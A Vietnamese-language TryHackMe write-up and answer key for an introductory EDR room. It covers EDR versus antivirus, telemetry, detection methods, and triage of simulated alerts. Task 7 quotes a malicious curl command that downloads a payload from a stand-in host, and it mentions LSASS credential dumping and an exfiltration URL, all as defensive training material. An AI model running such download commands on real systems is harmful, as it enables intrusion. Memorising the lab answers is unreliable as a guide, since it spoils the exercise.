# Introduction to EDR — TryHackMe Write-up

> **Room:** [Introduction to EDR](https://tryhackme.com/room/introductiontoedrs) · **Module:** Core SOC Solutions · **Độ khó:** Easy · **Thời gian:** ~60 phút
>
> **Mục tiêu:** Hiểu EDR (Endpoint Detection and Response) là gì, khác antivirus thế nào, kiến trúc agent–console, các loại telemetry, khả năng phát hiện/phản hồi và cách điều tra một alert trên EDR.

---

## Mục lục

- [Task 1 — Introduction](#task-1--introduction)
- [Task 2 — What is an EDR?](#task-2--what-is-an-edr)
- [Task 3 — Beyond the Antivirus](#task-3--beyond-the-antivirus)
- [Task 4 — How an EDR works?](#task-4--how-an-edr-works)
- [Task 5 — EDR Telemetry](#task-5--edr-telemetry)
- [Task 6 — Detection and Response Capabilities](#task-6--detection-and-response-capabilities)
- [Task 7 — Investigate an alert on EDR](#task-7--investigate-an-alert-on-edr)
- [Tổng hợp đáp án](#tổng-hợp-đáp-án)

---

## Task 1 — Introduction

**EDR** là giải pháp bảo mật **giám sát, phát hiện và phản hồi** các mối đe doạ nâng cao **ngay tại endpoint** (máy trạm, laptop, server).

Mục tiêu của room:
- Hiểu EDR là gì và khác antivirus (AV) ra sao.
- Kiến trúc của EDR (agent + console).
- Các loại telemetry mà EDR thu thập.
- Khả năng phát hiện và phản hồi.
- Điều tra một alert trên giao diện EDR mô phỏng.

**Q:** I am all set! → *No answer needed*

---

## Task 2 — What is an EDR?

Khi nhân viên làm việc từ xa, thiết bị nằm **ngoài vành đai mạng công ty** (firewall, IDS không còn bảo vệ). EDR giám sát liên tục **dù thiết bị ở đâu**.

**Các sản phẩm EDR phổ biến:** CrowdStrike Falcon, SentinelOne ActiveEDR, Microsoft Defender for Endpoint, OpenEDR, Symantec EDR. Kiến trúc tương tự nhau, chỉ khác tính năng và giao diện.

### 3 trụ cột của EDR

| Trụ cột | Ý nghĩa |
| :--- | :--- |
| **Visibility** (khả năng quan sát) | Ghi lại process, thay đổi registry, file/folder, hành vi người dùng → dựng **process tree** và **timeline** đầy đủ, hỗ trợ threat hunting |
| **Detection** (phát hiện) | Kết hợp **signature-based** và **behaviour-based**; phát hiện fileless malware, hành vi bất thường; thường map với **MITRE ATT&CK** |
| **Response** (phản hồi) | Isolate host, kill process, quarantine file, kết nối từ xa (**RTR — Real-Time Response**) để điều tra |

> ⚠️ EDR tập trung vào **host**, không phát hiện các mối đe doạ ở tầng mạng (việc đó dành cho NDR/IDS).

### Câu hỏi

**Q1: Which feature of EDR provides a complete context for all the detections?**
> **Đáp án:** `Visibility`

**Q2: Which process spawned sc.exe?** *(xem process tree trong ảnh của task)*
> **Đáp án:** `cmd.exe`

---

## Task 3 — Beyond the Antivirus

| | Antivirus (AV) | EDR |
| :--- | :--- | :--- |
| Cách phát hiện | **Signature** — so khớp mẫu đã biết | Giám sát **hành vi** liên tục |
| Malware mới / fileless | Thường bỏ lọt | Phát hiện qua hành vi bất thường |
| Phạm vi | Từng file | Toàn bộ chuỗi tấn công, quan hệ process, memory, network |

**Ví dụ sân bay:**
- **AV = immigration check** (kiểm tra hộ chiếu): chặn người có tên trong danh sách đen.
- **EDR = nhân viên an ninh** đi tuần trong sân bay: theo dõi hành vi, bắt được những gì cửa kiểm soát bỏ sót.

### Kịch bản tấn công: AV vs EDR

| Bước | Hành động của attacker | AV | EDR |
| :-: | :--- | :--- | :--- |
| 1 | Email phishing đính kèm file Word độc hại | Bỏ qua (không có signature) | Ghi nhận việc tải file |
| 2 | Người dùng mở file | Bỏ qua (Word là ứng dụng hợp lệ) | Ghi lại WINWORD.EXE chạy |
| 3 | Macro sinh ra PowerShell | Bỏ qua | **Cảnh báo** quan hệ cha–con bất thường |
| 4 | PowerShell bị obfuscate | Thường không phát hiện | **Cảnh báo** |
| 5 | Payload được inject vào `svchost.exe` | Không giám sát memory | **Phát hiện injection** |
| 6 | Mở kết nối ra ngoài (remote access) | Không thấy network | **Cảnh báo** kết nối outbound |
| 7 | Kết quả | Có thể đánh dấu **clean** | Alert cả chuỗi tấn công |

### Câu hỏi

**Q1: In the given analogy, what presents an AV?**
> **Đáp án:** `immigration check`

**Q2: Which legitimate process was hijacked by the attacker in the scenario?**
> **Đáp án:** `svchost.exe`

**Q3: Which security solution might mark this activity as clean?**
> **Đáp án:** `antivirus`

---

## Task 4 — How an EDR works?

### Thành phần

- **Agent (sensor):** cài trên từng endpoint, thu thập hoạt động và gửi về console **theo thời gian thực**; tự thực hiện phát hiện cơ bản (signature + behaviour). Gọi là *sensor* vì giống cảm biến nhiệt — chỉ đo và báo về.
- **Console:** dashboard trung tâm, dùng **machine learning** và **threat intelligence** để tương quan sự kiện và sinh alert; cho cái nhìn tổng thể về trạng thái bảo mật endpoint.

### Quy trình sau khi phát hiện

1. Analyst xem alert, ưu tiên theo mức độ (**Critical → High → Medium → Low → Informational**).
2. Điều tra bằng telemetry: file được chạy, process, network, registry.
3. Nếu là True Positive → **contain / remediate** ngay trên console.

EDR là một mảnh trong hệ sinh thái: cùng với **firewall, DLP, email gateway, IAM** — tất cả đổ log về **SIEM** để phân tích tập trung.

### Câu hỏi

**Q1: Which component of the EDR is responsible for collecting telemetry from the endpoints?**
> **Đáp án:** `Agent`

**Q2: An EDR agent is also known as a?**
> **Đáp án:** `sensor`

---

## Task 5 — EDR Telemetry

**Telemetry** = dữ liệu chi tiết agent thu thập — giống **hộp đen máy bay** của endpoint.

| Loại telemetry | Giúp phát hiện gì |
| :--- | :--- |
| Process execution / termination | Process lạ, quan hệ cha–con bất thường |
| **Network connections** | Kết nối **C2**, port lạ, lateral movement |
| Command-line activity | Lệnh CMD / PowerShell độc hại, obfuscation |
| File & folder modification | Ransomware mã hoá file, staging dữ liệu, drop malware |
| **Registry modification** | Persistence (Run keys), tắt Defender... |

Telemetry giúp: phân biệt hoạt động hợp lệ vs độc hại, cung cấp dữ liệu cho ML/TI, **dựng lại timeline** và tìm **root cause**.

### Câu hỏi

**Q1: Which telemetry data helps in detecting C2 communications?**
> **Đáp án:** `Network Connections`

**Q2: Where are the configuration settings of a Windows system primarily stored?**
> **Đáp án:** `registry`

---

## Task 6 — Detection and Response Capabilities

### Kỹ thuật phát hiện

| Kỹ thuật | Ví dụ |
| :--- | :--- |
| **Behavioural detection** | Word sinh ra PowerShell |
| **Anomaly detection** | Lệch khỏi baseline bình thường của user/host |
| **IOC matching** | So khớp hash, IP, domain, registry key với threat intel feed |
| **MITRE ATT&CK mapping** | Gắn detection với tactic/technique |
| **Machine learning** | Nhận diện tấn công nhiều giai đoạn |

> **IOC (Indicator of Compromise):** dấu vết pháp chứng mà cuộc tấn công để lại — hash file độc hại, IP độc hại, registry key bất thường...

### Khả năng phản hồi

| Hành động | Tác dụng |
| :--- | :--- |
| **Isolate host** | Cắt mạng của host (vẫn giữ kết nối tới EDR) → chặn lateral movement |
| **Terminate process** | Kill process độc hại, host vẫn hoạt động |
| **Quarantine** | Chuyển file nghi ngờ vào vùng cách ly |
| **Remote access** | Mở shell trên endpoint để điều tra |
| **Artefact collection** | Thu memory dump, event log, registry hive |

### Câu hỏi

**Q: Which feature of the EDR helps you identify threats based on known malicious behaviours?**
> **Đáp án:** `IOC Matching`

---

## Task 7 — Investigate an alert on EDR

**Kịch bản:** Bạn là SOC analyst ở **TECH THM**, cần triage các detection mức Medium/High trên EDR dashboard mô phỏng (bấm **View Site**). Trong mỗi detection, xem các tab **Process Info**, **Network Activity** và phần **Threat Intel**.

### Detection 1 — DESKTOP-HR01

Chuỗi: người dùng mở `invoice.docm` → `WINWORD.EXE` → `cmd.exe` → `curl.exe` tải payload:

```cmd
cmd.exe /c curl http://ayebd.thm/payload.exe -o C:\Users\Public\install.exe
```

**Q1: Which tool was launched by CMD.exe to download the payload on DESKTOP-HR01?**
> **Đáp án:** `cURL.exe`

**Q2: What is the absolute path to the downloaded malware on the DESKTOP-HR01 machine?**
> **Đáp án:** `C:\Users\Public\install.exe`

### Detection 2 — WIN-ENG-LAPTOP03 (Credential Dumping via LSASS Memory Access)

`syncsvc.exe` chạy từ thư mục Temp, truy cập bộ nhớ **LSASS** để dump credential, sau đó cố gắng exfil file dump.

**Q3: What is the absolute path to the suspicious syncsvc.exe on the WIN-ENG-LAPTOP03 machine?**
> **Đáp án:** `C:\Users\haris.khan\AppData\Local\Temp\syncsvc.exe`

**Q4: On which URL was the exfiltration attempt being made on WIN-ENG-LAPTOP03?** *(tab Network Activity → "Attempted exfil to")*
> **Đáp án:** `https://files-wetransfer.com/upload/session/ab12cd34ef56/dump_2025.dmp`

### Detection 3 — DESKTOP-DEV01 (Execution from AppData Directory)

**Q5: What was UpdateAgent.exe labelled by Threat Intel on DESKTOP-DEV01?**
> **Đáp án:** `Known internal IT utility tool`

> 💡 Bài học: không phải alert nào cũng là True Positive. Ở detection 3, Threat Intel cho biết đây là công cụ IT nội bộ, nên alert này có khả năng là **False Positive**. Luôn kiểm tra ngữ cảnh trước khi kết luận.

---

## Tổng hợp đáp án

| Task | Câu hỏi | Đáp án |
| :-: | :--- | :--- |
| 2 | Tính năng cung cấp đầy đủ ngữ cảnh | `Visibility` |
| 2 | Process sinh ra sc.exe | `cmd.exe` |
| 3 | Trong ví dụ, AV tương ứng với | `immigration check` |
| 3 | Process hợp lệ bị chiếm quyền | `svchost.exe` |
| 3 | Giải pháp có thể đánh dấu là clean | `antivirus` |
| 4 | Thành phần thu thập telemetry | `Agent` |
| 4 | Tên gọi khác của agent | `sensor` |
| 5 | Telemetry phát hiện C2 | `Network Connections` |
| 5 | Nơi lưu cấu hình Windows | `registry` |
| 6 | Phát hiện dựa trên hành vi độc hại đã biết | `IOC Matching` |
| 7 | Tool do CMD chạy để tải payload | `cURL.exe` |
| 7 | Đường dẫn malware trên DESKTOP-HR01 | `C:\Users\Public\install.exe` |
| 7 | Đường dẫn syncsvc.exe | `C:\Users\haris.khan\AppData\Local\Temp\syncsvc.exe` |
| 7 | URL exfiltration | `https://files-wetransfer.com/upload/session/ab12cd34ef56/dump_2025.dmp` |
| 7 | Nhãn Threat Intel của UpdateAgent.exe | `Known internal IT utility tool` |
